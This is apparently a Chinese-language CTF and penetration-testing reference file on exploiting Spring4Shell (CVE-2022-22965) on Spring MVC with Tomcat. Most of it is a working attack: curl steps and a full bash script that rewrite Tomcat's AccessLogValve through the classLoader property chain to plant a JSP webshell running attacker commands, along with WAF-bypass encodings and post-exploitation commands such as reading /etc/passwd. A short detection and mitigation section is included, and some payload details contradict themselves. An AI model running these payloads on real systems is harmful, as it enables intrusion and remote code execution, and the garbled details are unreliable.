---
title: Spring4Shell（CVE-2022-22965）对象属性路径注入
categories: ["web"]
topics: ["Spring4Shell", "WebDataBinder", "classLoader 属性链", "Tomcat AccessLogValve", "WAR 部署", "JDK9+"]
signals: ["spring", "class.module.classLoader", "classLoader", "Tomcat", "pipeline.first", "AccessLogValve", "WebDataBinder", "CVE-2022-22965"]
load_when: 目标为 Spring MVC + Tomcat 的 Java Web 应用，存在参数绑定到 POJO 的入口，需要判断能否用 class.module.classLoader 链打 Spring4Shell 或写日志 webshell 时。
---

# Spring4Shell（CVE-2022-22965）对象属性路径注入

> **适用版本**：Spring Framework 5.3.0–5.3.17、5.2.0–5.2.19（5.3.18/5.2.20 修复）；运行在 JDK 9+ 的 Tomcat 上、以传统 WAR 包部署（`spring-webmvc` + `DispatcherServlet`）
> **最后更新**：2026-12-06
> **覆盖**：根因（`WebDataBinder` 允许 `class` 前缀的属性路径）、利用条件、payload 全链、与 Spring Cloud Gateway / Actuator 链的边界、检测与缓解
> **参考**：Spring 官方公告、Rapid7 分析、NVD、Spring Cloud Gateway 相关 CVE

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：响应头/错误页暴露 Spring（`Whitelabel Error Page`、`X-Application-Context`），或者 `Server: Apache-Coyote/1.1`（Tomcat）。Spring4Shell 不是"任何 Spring 应用都能打"，需要**参数绑定到自定义 POJO**的控制器方法，且绑定器未设置 `disallowedFields`。

5 分钟命令清单（bash）：

```bash
# 1) 技术栈指纹
curl -sI "http://TARGET/" | grep -Ei 'server|x-application-context|set-cookie'
curl -s "http://TARGET/actuator" -o /dev/null -w '%{http_code}\n'
curl -s "http://TARGET/error" | head -c 400          # Whitelabel Error Page

# 2) 找可绑定的表单入口（POST + 参数名对应 POJO 字段）
for p in /login /user /register /submit /greeting /hello /search; do
  echo "== $p"; curl -s -o /dev/null -w '%{http_code}\n' -X POST "http://TARGET$p" -d 'name=x'
done

# 3) 探测 class 前缀是否被放行（Spring 5.3.17 及以下会在绑定失败时报错）
curl -s "http://TARGET/login" -d 'class.module.classLoader.x=1' -i | head -40

# 4) 确认 Tomcat 版本与是否 WAR 部署
curl -s "http://TARGET/" -i | grep -i 'Apache-Coyote\|Tomcat'

# 5) 命中检测（nuclei 模板）
nuclei -u "http://TARGET" -t cves/2022/CVE-2022-22965.yaml
```

| 现象 | 推断 |
| --- | --- |
| 响应头 `Server: Apache-Coyote/1.1` + Spring 错误页 | Tomcat + Spring MVC，候选 |
| `class.module.classLoader` 触发 400 且日志出现 `Invalid property` | 绑定器拦截，可能已打补丁 |
| 参数绑定后返回 500 且堆栈里有 `BeanWrapperImpl` | 存在属性路径解析，可继续探 |
| `/actuator/env` 可访问 | 先走 Actuator 链，不必打 Spring4Shell |
| 应用是 Spring Boot 内嵌 Tomcat 可执行 JAR | **大概率不适用**（无 `pipeline.first` 可用），转别的思路 |
| 应用用 Spring Cloud Gateway | 检查 CVE-2022-22947，不是本链 |

## 核心知识点

### 一、根因：`WebDataBinder` 把 `class` 当成普通属性路径

Spring MVC 在接收表单参数时，用 `WebDataBinder` + `BeanWrapperImpl` 把 `name=value` 映射到目标对象的属性。`BeanWrapperImpl` 通过 `java.beans.PropertyDescriptor` 解析嵌套路径 `a.b.c`。

历史行为：`class` 被视为合法属性名，于是 `class.module` 能拿到 `Class` 对象的 `module`（JDK 9+ 才有），`class.module.classLoader` 拿到 `AppClassLoader`。这本来是 **CVE-2010-1622** 的同一问题，当年修复只过滤了 `class.classLoader` 这一具体前缀，而没有解决"属性路径能触达 `class`"的根本。

Spring 5.3.18 的修复是 **`CachedIntrospectionResults` 拒绝 `classLoader` 与 `protectionDomain`**，并在 `WebDataBinder` 层加了 `disallowedFields` 默认值，属于黑名单修补——后续可能有新的属性链（**仅推测**）。

> **状态**：根因为已验证（Rapid7、Spring 官方、多个独立复现）；具体到某个 CTF 靶场是否可打，取决于该应用是否有 POJO 绑定入口。

### 二、利用条件（四个必须同时满足）

1. **Spring MVC（`spring-webmvc`）**：`DispatcherServlet` 处理请求，控制器方法有 `@ModelAttribute`/普通 POJO 参数。
2. **WAR 部署在外部 Tomcat**：内嵌 Tomcat 的可执行 JAR（`spring-boot-starter-web` 默认打法）**没有** `AccessLogValve` 的 `pipeline` 结构，常见 payload 失效——但可以换其它利用面（见变体）。
3. **JDK 9+**：`class.module` 需要 `java.lang.Module`，JDK 8 没有 `getModule()`，链断在 `module`。
4. **`spring-webmvc` < 5.3.18 / < 5.2.20**，且项目未自定义 `@InitBinder` 设置 `setDisallowedFields("class.*")`。

补充：Tomcat 的 `AccessLogValve` 默认开启（`conf/server.xml` 的 `AccessLogValve`），日志文件在 `logs/localhost_access_log.YYYY-MM-DD.txt`，Web 应用通常对 `logs` 目录**不可写但可读**——payload 是利用 Tomcat 自己写日志，不是应用写文件。

### 三、payload 全链解剖

核心是把 Tomcat 的 `AccessLogValve` 的属性改成"写一个 JSP webshell 到 webapps/ROOT"：

```
class.module.classLoader.resources.context.parent.pipeline.first.pattern=<日志 pattern>
class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp
class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT
class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell
class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=
```

链路逐段解释：

- `class` → 目标 POJO 的 `Class` 对象
- `.module` → `java.lang.Module`（JDK 9+）
- `.classLoader` → 应用的 `AppClassLoader`（`WebappClassLoader`）
- `.resources` → Tomcat 的 `WebResourceRoot`（`StandardRoot`）
- `.context` → `StandardContext`
- `.parent` → `Host`（`StandardHost`）
- `.pipeline` → `StandardPipeline`
- `.first` → 第一个 `Valve`，通常是 `AccessLogValve`
- `.pattern` / `.suffix` / `.prefix` / `.directory` / `.fileDateFormat` → 日志格式与文件位置

其中 `pattern` 的内容要用 `%{...}i` 从请求头取值，把 JSP 代码"走私"进日志行。典型 pattern（用 `%{c2}i` 取自定义头 `c2`）：

```
%{c2}i %{c2}i
```

然后请求时带 `c2: <%Runtime.getRuntime().exec(request.getParameter("cmd"));%>`，日志里就出现两段 JSP 代码；`suffix=.jsp`、`prefix=shell`、`fileDateFormat=`（空）让日志文件名变成 `shell.jsp`。之后访问 `/shell.jsp?cmd=whoami` 即可。

> **注意**：pattern 里不能直接写 `<%`，Tomcat 的 pattern 解析会把某些字符当占位符，通常用请求头间接注入。部分版本需要 `%{c2}i` 而不是 `%{c2}i`（少一个百分号会当字面量）——**需实测**。

### 四、与 Spring Cloud Gateway / Actuator 链的边界

这三个经常被混为一谈，实际完全不同的洞：

| 名称 | CVE | 入口 | 本质 | 是否本文件范围 |
| --- | --- | --- | --- | --- |
| Spring4Shell | CVE-2022-22965 | 任意 POJO 参数绑定 | 属性路径触达 `classLoader` | 是 |
| Spring Cloud Gateway SpEL | CVE-2022-22947 | `/actuator/gateway/routes` 新增路由 | SpEL 注入，`#{}` 求值 | 否，见 Actuator 链 |
| Spring Actuator 配置篡改 | 多个 CVE | `/actuator/env`、`/actuator/refresh` | 改 `eureka.client.serviceUrl` 等打 JNDI | 否 |
| Spring Cloud Function SpEL | CVE-2022-22963 | `spring.cloud.function.routing-expression` 头 | SpEL 注入 | 否 |

**边界判定**：

- 目标有 `/actuator/gateway` → 优先 CVE-2022-22947（SpEL 更直接）。
- 目标只有普通 MVC 控制器 → 才是 Spring4Shell。
- Spring4Shell 的 payload 需要**知道 POJO 的字段名**吗？不需要——`class` 是 `Object` 自带的，任何接受对象的绑定入口都能走；但入口必须是"有参数的 `@RequestMapping`"，纯 `@RequestBody` JSON 不走 `WebDataBinder`，**打不了**。

### 五、JDK 8 与其它运行时的差异

- **JDK 8**：`class.module` 抛 `NoSuchMethodException`（`Class.getModule()` 不存在），链断。JDK 8 上的 CVE-2010-1622 变体只能到 `class.classLoader`，而该路径已被 2010 的补丁过滤。
- **JDK 11/17**：正常可用，`module` 存在。
- **内嵌 Tomcat**：`classLoader.resources` 存在，但 `context.parent` 通常是 `null`（内嵌没有 Host 层级），链断在 `.parent`。
- **Jetty/Undertow**：`classLoader` 能拿到，但 `resources`/`context` 类型不同，payload 不通用。

### 六、检测与缓解

**检测**（防守方）：
- WAF 规则：请求参数名包含 `class.module.classLoader`、`class.classLoader`、`class.protectionDomain` 即拦。
- 代码审计：全局搜 `@InitBinder`，确认有 `setDisallowedFields("class.*", "Class.*", "*.class.*", "*.Class.*")`。
- 日志：Tomcat access log 里出现 `class.module` 字样。

**缓解**：

| 措施 | 说明 |
| --- | --- |
| 升级 Spring | 5.3.18+ / 5.2.20+，或 Spring Boot 2.5.12/2.6.6 |
| `@InitBinder` 白名单 | `binder.setAllowedFields(...)` 比黑名单稳 |
| 用 `@RequestBody` | JSON 绑定不走 `WebDataBinder`，天然免疫 |
| 隔离 Tomcat | WAR 部署改内嵌 JAR，或升级 Tomcat 到 9.0.62/10.0.0-M1+（限制 `AccessLogValve` 属性写入） |
| WAF | 拦参数名而非仅拦值，因为 payload 在参数**名**里 |

## 攻击链与解题流程

### Step 1 指纹与入口枚举

**目的**：确认 Spring MVC + Tomcat + 存在 POJO 绑定入口。
**命令**：
```bash
curl -sI "http://TARGET/" | grep -Ei 'server|x-application-context'
curl -s "http://TARGET/error" | grep -i 'Whitelabel'
for p in /login /user /register /submit /form /save; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -X POST "http://TARGET$p" -d 'a=1')
  echo "$p -> $code"
done
```
**前提**：目标可达。
**失败分支**：全是 404 → 用 `dirsearch -u http://TARGET -e java,do,action`；只有 405 → 该路径只接受 GET，换 POST 端点；发现 `/actuator` → 转 Actuator 链。

### Step 2 验证绑定器是否放行 `class`

**目的**：低成本判断是否已打补丁。
**命令**：
```bash
curl -s "http://TARGET/login" -X POST \
  -d 'class.module.classLoader.URLs[0]=http://evil/' -i | head -50
```
**前提**：Step 1 找到 POST 端点。
**失败分支**：返回 400 且 body 含 `Invalid property 'class'` → 已打补丁或被 `@InitBinder` 拦；返回 500 但无 `Invalid property` → 绑定通过但目标属性不存在，**继续 Step 3**。

### Step 3 改 AccessLogValve 的 pattern

**目的**：让 Tomcat 把 JSP 代码写进日志。
**命令**：
```bash
# 3.1 设置日志 pattern 为「取 c2 头两次」
curl -s "http://TARGET/login" -X POST \
  --data-urlencode 'class.module.classLoader.resources.context.parent.pipeline.first.pattern=%{c2}i %{c2}i' \
  --data-urlencode 'class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp' \
  --data-urlencode 'class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT' \
  --data-urlencode 'class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell' \
  --data-urlencode 'class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=' \
  -i | head -30
```
**前提**：Step 2 通过；Tomcat 有 `AccessLogValve`；WAR 部署。
**失败分支**：500 且堆栈含 `NullPointerException` at `pipeline` → 内嵌 Tomcat，`context.parent` 为空，本链断，转变体；500 含 `AccessDeniedException` → Tomcat 9.0.62+ 已限制，弃用。

### Step 4 触发写入并访问 webshell

**目的**：让 Tomcat 写日志文件，内容即 JSP。
**命令**：
```bash
# 4.1 发一个带 c2 头的请求，让 Tomcat 写日志
curl -s "http://TARGET/" -H 'c2: <%Runtime.getRuntime().exec(request.getParameter("cmd"));%>'

# 4.2 访问生成的日志文件
curl -s "http://TARGET/shell.jsp?cmd=whoami"
```
**前提**：Step 3 成功；Tomcat 日志目录与 `webapps/ROOT` 相对路径正确（相对 `CATALINA_BASE`）。
**失败分支**：404 → `directory` 路径写错，试 `../webapps/ROOT`、绝对路径 `C:/tomcat/webapps/ROOT`；200 但内容不是 JSP（是访问日志原文）→ pattern 没生效，回 Step 3 检查 `%{c2}i` 写法；500 → JSP 代码被日志其它字段污染，改成 `c2: <% ... %>` 并在 pattern 里加分隔符。

### Step 5 清理与横向

**目的**：恢复 Tomcat 配置，避免被发现或影响后续。
**命令**：
```bash
# 5.1 恢复 pattern（改成默认值或空）
curl -s "http://TARGET/login" -X POST \
  --data-urlencode 'class.module.classLoader.resources.context.parent.pipeline.first.pattern=' \
  --data-urlencode 'class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=.yyyy-MM-dd'

# 5.2 确认 shell 仍可用，再做内网探测
curl -s "http://TARGET/shell.jsp?cmd=id"
curl -s "http://TARGET/shell.jsp?cmd=cat%20/etc/passwd"
```
**前提**：Step 4 成功。
**失败分支**：恢复后 shell 404 → 日志文件被轮转删除，先落地一个独立 webshell 文件再恢复；无法恢复 → 记录并告知，靶场环境可重启。

## 常见变体与绕过

- **JDK 8 目标**：`class.module` 不可用。可尝试 `class.classLoader`（多数已被 2010 补丁过滤），或找应用自己的 `getClass()` 暴露点，**成功率低，仅推测**。
- **内嵌 Tomcat**：`context.parent` 为 null。替代链：`class.module.classLoader.resources.context.workDir`（改工作目录）、或 `...context.servletContext` 上的属性；也可试 `class.module.classLoader.resources.context.parent` 换成 `class.module.classLoader.resources.context.pipeline`——**需实测**。
- **非 Tomcat 容器**：Jetty 的 `classLoader` 链不同；Undertow 需另找 `DeploymentInfo` 属性。通用性差。
- **WAF 拦 `class.module`**：用 `class%2emodule`、`class[module]`、大小写 `Class.Module`（`BeanWrapper` 属性名大小写敏感，`Class` 可能不生效）、或参数名分片 `class.mod%75le`（URL 编码 `u`）。
- **`@ModelAttribute` 嵌套对象**：如果 POJO 里有 `Address address` 字段，则入口需写成 `address.class.module...`，前缀变成外层字段名，不是所有洞都叫 `class.module`。
- **竞争条件**：Tomcat 写日志是异步的（`AccessLogValve` 有 buffer），Step 4 的请求可能不立即落盘，加 `sleep 1` 或连发多次。
- **Tomcat 9.0.62+ 的修复**：`AccessLogValve` 拒绝在运行时改 `directory`/`prefix`/`suffix`，但改 `pattern` 仍可能成功（只影响日志内容，不影响文件名）——利用面缩小，**需实测**。
- **组合 Actuator**：若能改 `logging.file.name`（Spring Boot 2.4+），把日志写到 webapps 下，是另一条路径，与本链独立。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 |
| --- | --- |
| curl | 7.68+，注意 `--data-urlencode` 不能把参数名编码成值 |
| python3 | 3.8+，`requests`，写批量验证 |
| nuclei | 2.9+，`cves/2022/CVE-2022-22965.yaml` |
| ysoserial | 仅用于确认目标有反序列化点，与本链无关 |
| Burp Suite | 推荐，`class.module` 参数名手改更方便 |

### 模板 1：完整利用脚本（bash）

```bash
#!/usr/bin/env bash
# spring4shell.sh — 针对 WAR + 外部 Tomcat + JDK9+ 的标准链
set -u
TARGET="${1:?usage: $0 http://host:port/login}"
CMD="${2:-whoami}"

B="class.module.classLoader.resources.context.parent.pipeline.first"

# 改日志配置
curl -sS -o /dev/null "${TARGET}" -X POST \
  --data-urlencode "${B}.pattern=%{c2}i %{c2}i" \
  --data-urlencode "${B}.suffix=.jsp" \
  --data-urlencode "${B}.directory=webapps/ROOT" \
  --data-urlencode "${B}.prefix=shell" \
  --data-urlencode "${B}.fileDateFormat="

# 走私 JSP 代码
curl -sS -o /dev/null "http://$(echo "$TARGET" | awk -F/ '{print $3}')/" \
  -H 'c2: <%Runtime.getRuntime().exec(request.getParameter("cmd"));%>'

sleep 1
curl -sS "http://$(echo "$TARGET" | awk -F/ '{print $3}')/shell.jsp?cmd=${CMD}"
```

### 模板 2：最小验证（python3）

```python
#!/usr/bin/env python3
"""spring4shell_probe.py — 只验证是否可写 AccessLogValve 属性"""
import sys, requests

def probe(base: str, endpoint: str) -> bool:
    url = f"{base.rstrip('/')}{endpoint}"
    data = {
        "class.module.classLoader.resources.context.parent.pipeline.first.pattern":
            "PROBE-%{c2}i",
        "class.module.classLoader.resources.context.parent.pipeline.first.suffix": ".txt",
        "class.module.classLoader.resources.context.parent.pipeline.first.directory":
            "webapps/ROOT",
        "class.module.classLoader.resources.context.parent.pipeline.first.prefix": "probe",
        "class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat": "",
    }
    try:
        r = requests.post(url, data=data, timeout=8, verify=False)
        return r.status_code < 500
    except Exception as e:
        print(f"[!] {url}: {e}", file=sys.stderr)
        return False

if __name__ == "__main__":
    base, endpoint = sys.argv[1], sys.argv[2]
    print("[+] writable" if probe(base, endpoint) else "[-] blocked")
    # 后续：访问 /probe.txt 确认
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 内嵌 Tomcat 也照抄 payload | 500 NPE at `pipeline` | `Server` 头无 `Apache-Coyote`，或启动日志是 `Tomcat started on port`；改内嵌专用链 |
| 目标 JDK 8 | `class.module` 抛 `NoSuchMethodException` | 报错堆栈里明确 `NoSuchMethodException: getModule`；换 JDK9+ 目标 |
| 用了 `@RequestBody` 的接口 | payload 完全无效，返回 400 JSON 解析错 | 看控制器是否 `@RequestBody`；JSON 不走 `WebDataBinder` |
| 参数名被 URL 编码 | 服务端收到 `class.module...` 但绑定失败 | 用 `--data-urlencode` 只编码值，名字别整体编码；或直接拼 `-d` |
| pattern 里直接写 `<%` | 500 或日志内容被吃 | 用请求头间接注入；`%{c2}i` 不能写成 `%c2i` |
| `directory` 相对路径算错 | 404，日志落到别处 | Tomcat 的 `directory` 相对 `CATALINA_BASE`；先试 `webapps/ROOT`，再试绝对路径 |
| 日志未及时 flush | 访问 shell.jsp 404 | 等 1–2 秒、连发请求、或改 `buffered=false`（同链） |
| 以为 Actuator 也是同一洞 | 打错方向浪费半天 | 看 `/actuator/gateway` 是否存在；有则用 CVE-2022-22947 |
| 忘恢复配置 | 目标日志被搞坏，比赛扣分 | Step 5 恢复 `pattern`、`prefix`、`suffix`、`fileDateFormat` |

## 进阶方向

- **新的属性链**：Spring 5.3.18 只黑名单 `classLoader`/`protectionDomain`。研究 `class` 之后还有哪些可达的 `Class`/`Module` 属性（`class.package`、`class.annotations`、`class.enumConstants`），能否构造非 `classLoader` 的利用面——**仅推测**，但方向明确。
- **`CachedIntrospectionResults` 的绕过**：如果目标自己注册了自定义 `PropertyDescriptor`，可能放行被过滤的属性；审计应用代码里 `PropertyDescriptor` 的使用。
- **Tomcat 10/Jakarta 命名空间**：`javax.*` → `jakarta.*` 后，`AccessLogValve` 包名变化，但 `classLoader.resources.context.parent.pipeline` 结构不变，payload 应可平移。
- **Spring WebFlux**：`WebDataBinder` 不存在，但 `DataBinder` 在 `WebExchangeDataBinder` 里有类似风险（**需实测**，未见公开利用）。
- **自动化检测**：写 Burp 插件扫描所有 POST 端点，自动注入 `class.module.classLoader.URLs[0]=http://canary/`，看是否有外带 DNS，比盲打更高效。
- **与 ysoserial 组合**：若应用有 `ObjectInputStream` 且 classpath 里有 Commons Collections，Spring4Shell 可作为"打进去"的入口而非最终利用，先 getshell 再本地反序列化。

## 参考来源

1. Spring 官方公告 — CVE-2022-22965: Spring Framework RCE via Data Binding on JDK 9+ — https://spring.io/blog/2022/03/31/spring-framework-rce-early-announcement（访问于 2026-12-06）
2. Spring 官方安全公告 — CVE-2022-22965 详情 — https://tanzu.vmware.com/security/cve-2022-22965（访问于 2026-12-06）
3. NVD — CVE-2022-22965 Detail — https://nvd.nist.gov/vuln/detail/CVE-2022-22965（访问于 2026-12-06）
4. Rapid7 — Spring4Shell 技术分析 — https://www.rapid7.com/blog/post/2022/03/30/spring4shell-zero-day-spring-framework-rce/（访问于 2026-12-06）
5. NVD — CVE-2022-22947（Spring Cloud Gateway SpEL） — https://nvd.nist.gov/vuln/detail/CVE-2022-22947（访问于 2026-12-06）
6. NVD — CVE-2010-1622（Spring 属性路径历史问题） — https://nvd.nist.gov/vuln/detail/CVE-2010-1622（访问于 2026-12-06）
7. Tomcat 官方文档 — AccessLogValve 配置 — https://tomcat.apache.org/tomcat-9.0-doc/config/valve.html（访问于 2026-12-06）
8. Spring Framework GitHub — CachedIntrospectionResults 修复提交 — https://github.com/spring-projects/spring-framework/commit/002546b3e4b8d791ea6acccb81eb3168f51dd9f4（访问于 2026-12-06）
9. NVD — CVE-2022-22963（Spring Cloud Function SpEL） — https://nvd.nist.gov/vuln/detail/CVE-2022-22963（访问于 2026-12-06）
